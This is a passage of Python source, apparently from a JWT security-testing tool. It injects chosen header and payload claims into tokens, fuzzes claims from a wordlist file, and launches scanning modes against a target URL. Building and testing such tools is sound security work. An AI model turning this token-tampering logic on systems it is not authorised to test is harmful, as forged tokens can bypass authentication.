        if args.sign:
            signingToken(headerDict, payloadDict)
    newheadDict = headerDict
    newpaylDict = payloadDict
    injectionfile = ""
    if args.headerclaim:
        if not args.headervalue:
            cprintc(
                "Must specify header values to match header claims to inject.",
                "red",
            )
            exit(1)
        if len(args.headerclaim) != len(args.headervalue):
            cprintc(
                "Amount of header values must match header claims to inject.", "red"
            )
            exit(1)
        for headerclaim, headervalue in zip(args.headerclaim, args.headervalue):
            if os.path.isfile(headervalue):
                injectionfile = ["header", headerclaim, headervalue]
            else:
                newheadDict, newHeadB64 = injectheaderclaim(
                    headerclaim, headervalue
                )
                newContents = genContents(newheadDict, payloadDict)
                headerDict, payloadDict, sig, contents = validateToken(
                    newContents + "." + sig
                )
    if args.payloadclaim:
        if not args.payloadvalue:
            cprintc(
                "Must specify payload values to match payload claims to inject.",
                "red",
            )
            exit(1)
        if len(args.payloadclaim) != len(args.payloadvalue):
            cprintc(
                "Amount of payload values must match payload claims to inject.",
                "red",
            )
            exit(1)
        for payloadclaim, payloadvalue in zip(args.payloadclaim, args.payloadvalue):
            if os.path.isfile(payloadvalue):
                injectionfile = ["payload", payloadclaim, payloadvalue]
            else:
                newpaylDict = injectpayloadclaim(payloadclaim, payloadvalue)
        newContents = genContents(headerDict, newpaylDict)
        headerDict, payloadDict, sig, contents = validateToken(newContents + "." + sig)
    if injectionfile:
        if args.mode:
            cprintc("Fuzzing cannot be used alongside scanning modes", "red")
            exit(1)
        cprintc("Fuzzing file loaded: " + injectionfile[2], "cyan")
        with open(
            injectionfile[2], "r", encoding="utf-8", errors="ignore"
        ) as valLst:
            nextVal = valLst.readline()
            cprintc("Generating tokens from injection file...", "cyan")
            utf8errors = 0
            wordcount = 0
            while nextVal:
                if injectionfile[0] == "payload":
                    newpaylDict = injectpayloadclaim(injectionfile[1], nextVal.rstrip())
                    newContents = genContents(headerDict, newpaylDict)
                    headerDict, payloadDict, sig, contents = validateToken(
                        newContents + "." + sig
                    )
                elif injectionfile[0] == "header":
                    newheadDict, newHeadB64 = injectheaderclaim(
                        injectionfile[1], nextVal.rstrip()
                    )
                    newContents = genContents(newheadDict, payloadDict)
                    headerDict, payloadDict, sig, contents = validateToken(
                        newContents + "." + sig
                    )
                injectOut(newheadDict, newpaylDict)
                nextVal = valLst.readline()
        exit(0)
    else:
        if not args.mode:
            injectOut(newheadDict, newpaylDict)
            exit(0)
    if args.mode:
        if not config["argvals"]["targeturl"] and not args.bare:
            cprintc("No target secified (-t), cannot scan offline.", "red")
            exit(1)
        runScanning()
    runActions(newheadDict, newpaylDict)
    exit(0)
